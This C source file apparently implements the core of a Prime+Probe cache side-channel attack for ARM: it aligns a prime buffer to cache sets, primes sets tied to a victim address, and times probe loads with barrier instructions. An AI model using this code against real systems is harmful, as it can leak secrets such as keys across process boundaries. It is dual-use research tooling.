#include <math.h>
#include <stdlib.h>
#include <stdio.h>
#include "pp.h"
bsize_t PpSize_to_bsize(size_t s){
    return log2l(s);
}
size_t PpBsize_to_size(bsize_t b){
    return 1ul<<b;
};

PpCacheInfo_t PpCacheInfo_ARMinit(size_t size,uint32_t assoc){
    PpCacheInfo_t r;
    r.size=size;
    r.assoc=assoc;
    r.line_bsize=6;
    r.index_bsize=PpSize_to_bsize(size/assoc)-r.line_bsize;
    r.pageoffset_bsize=12;
    return r;
}
size_t PpCacheInfo_index_mask(PpCacheInfo_t* pp_ci){
    return PpBsize_to_size(pp_ci->index_bsize)-1;
}
size_t PpCacheInfo_line_size(PpCacheInfo_t* pp_ci){
    return PpBsize_to_size(pp_ci->line_bsize);
}
size_t PpCacheInfo_pagesize(PpCacheInfo_t* pp_ci){
    return PpBsize_to_size(pp_ci->pageoffset_bsize);
}
void PpCacheInfo_dbg(PpCacheInfo_t* pp_ci){
    printf("CacheInfo@%lx:\n",(uint64_t)pp_ci);
    printf("\t-size=%lx\n",pp_ci->size);
    printf("\t-assoc=%u\n",pp_ci->assoc);
    printf("\t-line_bsize=%i\n",pp_ci->line_bsize);
    printf("\t-index_bsize=%i\n",pp_ci->index_bsize);
    printf("\t-pageoffset_bsize=%i\n",pp_ci->pageoffset_bsize);
}



PpResult_t PpTask_allocate_prime(PpTask_t* pp_ta){
    pp_ta->prime_size=pp_ta->info.size;
    size_t size_to_allocate=pp_ta->prime_size;
    size_t pagesize=PpCacheInfo_pagesize(&(pp_ta->info));
    
    size_t line_size=PpBsize_to_size(pp_ta->info.line_bsize);
    size_t set_size=PpBsize_to_size(pp_ta->info.line_bsize+pp_ta->info.index_bsize);
    size_t bound_size=pagesize>set_size?pagesize:set_size;
    size_t bound_mask=bound_size-1;
    //considering bigest boundaries alignment
    size_to_allocate+=bound_size;
    pp_ta->prime_alloc=calloc(size_to_allocate,1);
    printf("alloc_end=%lx\n",pp_ta->prime_alloc+bound_size);
    //realign
    pp_ta->prime_set=(char*)(((size_t)pp_ta->prime_alloc+(bound_size))&~bound_mask);
    printf("set_end=%lx\n",pp_ta->prime_set+pp_ta->prime_size);
    pp_ta->prime_res_len=pp_ta->prime_size/line_size;
    pp_ta->prime_res=malloc(sizeof(PpTime_t)*pp_ta->prime_res_len);
    return PP_RESULT_OK;
}
PpResult_t PpTask_free_prime(PpTask_t* pp_ta){
    pp_ta->prime_size=0;
    pp_ta->prime_set=NULL;
    pp_ta->prime_res_len=0;
    free(pp_ta->prime_res);
    pp_ta->prime_res=NULL;
    free(pp_ta->prime_alloc);
    pp_ta->prime_alloc=NULL;
    return PP_RESULT_OK;
}


PpTask_t* PpTask_init(PpCacheInfo_t* pp_ci,size_t victim_addr,PpVictimState_t  vic_st){
    PpTask_t* pp_ta=malloc(sizeof(PpTask_t));
    pp_ta->info=*pp_ci;
    pp_ta->victim=victim_addr;
    pp_ta->vic_state=vic_st;
    PpTask_allocate_prime(pp_ta);
    return pp_ta;
}
PpResult_t PpTask_prime_all(PpTask_t* pp_ta){
    return  PpTask_prime(pp_ta,0,1);
}

PpResult_t PpTask_probe_victim(PpTask_t* pp_ta){
    size_t index_mask=index_mask=PpCacheInfo_index_mask(&(pp_ta->info));
    size_t index_unknown=PpBsize_to_size(
            pp_ta->info.line_bsize+pp_ta->info.index_bsize- pp_ta->info.pageoffset_bsize
            );
    size_t step,index;
    switch(pp_ta->vic_state){
        case PP_VICTIM_TR_UKN:
        case PP_VICTIM_VIRT:
        case PP_VICTIM_TR_FAIL:
            step=(index_mask+1)/index_unknown;
            index=pp_ta->victim&(step-1);
        break;
        case PP_VICTIM_PHYS:
        case PP_VICTIM_TR_SUCC:
            step=index_mask+1;
            index=(pp_ta->victim>>pp_ta->info.line_bsize)&index_mask;
        break;
        default:
        case  PP_VICTIM_NONE:
        step=1;
        index=0;
        break;
    }
    return PpTask_probe(pp_ta,index,step);
}
PpResult_t PpTask_prime_victim(PpTask_t* pp_ta){
    size_t index_mask=index_mask=PpCacheInfo_index_mask(&(pp_ta->info));
    size_t index_unknown=PpBsize_to_size(
            pp_ta->info.line_bsize+pp_ta->info.index_bsize- pp_ta->info.pageoffset_bsize
            );
    size_t step,index;
    switch(pp_ta->vic_state){
        case PP_VICTIM_TR_UKN:
        case PP_VICTIM_VIRT:
        case PP_VICTIM_TR_FAIL:
            step=(index_mask+1)/index_unknown;
            index=pp_ta->victim&(step-1);
        break;
        case PP_VICTIM_PHYS:
        case PP_VICTIM_TR_SUCC:
            step=index_mask+1;
            index=(pp_ta->victim>>pp_ta->info.line_bsize)&index_mask;
        break;
        default:
        case  PP_VICTIM_NONE:
        step=1;
        index=0;
        break;
    }
    return PpTask_prime(pp_ta,index,step);
}

void PpTask_access(size_t addr);
inline void PpTask_access(size_t addr){
    __asm("ISB\n DSB SY\n");
    __asm("LDR x15,[%0]\n"::"r"(addr):"x15");
    __asm("ISB\n DSB SY\n");
}

//probe the prime set starting at index : **start_index** and 
//by steping based on **step** which contains the number of line contains in each step;
PpResult_t PpTask_probe(PpTask_t* pp_ta,uint32_t start_index,size_t step){//step is in line
    size_t line_size=PpCacheInfo_line_size(&(pp_ta->info));
    size_t start_addr=(size_t)pp_ta->prime_set+start_index*line_size;
    size_t real_step=line_size*step;
    size_t addr=start_addr;
    for(int i=start_index;i<pp_ta->prime_res_len;i+=step){
        pp_ta->prime_res[i]=get_time_stamp();
        PpTask_access(addr);
        pp_ta->prime_res[i]=get_time_stamp()-pp_ta->prime_res[i];
        addr+=real_step;
    }
    return PP_RESULT_OK;
}
void PpTask_addr_dbg(PpTask_t* pp_ta,size_t addr){
    size_t line_size=PpCacheInfo_line_size(&pp_ta->info);
    size_t line_offset=addr&(line_size-1);
    size_t index_mask=PpCacheInfo_index_mask(&pp_ta->info);
    size_t index=index_mask&(addr>>pp_ta->info.line_bsize);
    printf("addr@%lx=> off=%lx,index=%lx\n",addr,line_offset,index);
}

PpResult_t PpTask_prime(PpTask_t* pp_ta,uint32_t start_index,size_t step){//step is in line
    size_t line_size=PpCacheInfo_line_size(&(pp_ta->info));
    size_t start_addr=(size_t)pp_ta->prime_set+start_index*line_size;
    size_t real_step=line_size*step;
    size_t addr=start_addr;
    for(int i=start_index;i<pp_ta->prime_res_len;i+=step){
        pp_ta->prime_res[i]=0;
        PpTask_access(addr);
       // PpTask_addr_dbg(pp_ta,addr);
        addr+=real_step;
    }
    return PP_RESULT_OK;
}



void PpTask_dbg(PpTask_t* pp_ta){
    printf("PpTask@%lx:\n",(uint64_t)pp_ta);
    printf("\t-info:");
    PpCacheInfo_dbg(&(pp_ta->info));
    printf("\t-prime_alloc=%lx\n",(uint64_t)pp_ta->prime_alloc);
    printf("\t-prime_set=%lx\n",(uint64_t)pp_ta->prime_set);
    printf("\t-prime_size=%lx\n",(uint64_t)pp_ta->prime_size);
    printf("\t-prime_res=%lx\n",(uint64_t)pp_ta->prime_res);
    printf("\t-prime_res_len=%li\n",(uint64_t)pp_ta->prime_res_len);
    printf("\t-victim=%lx\n",(uint64_t)pp_ta->victim);
    printf("\t-vic_state=%lu\n",(uint64_t)pp_ta->vic_state);
}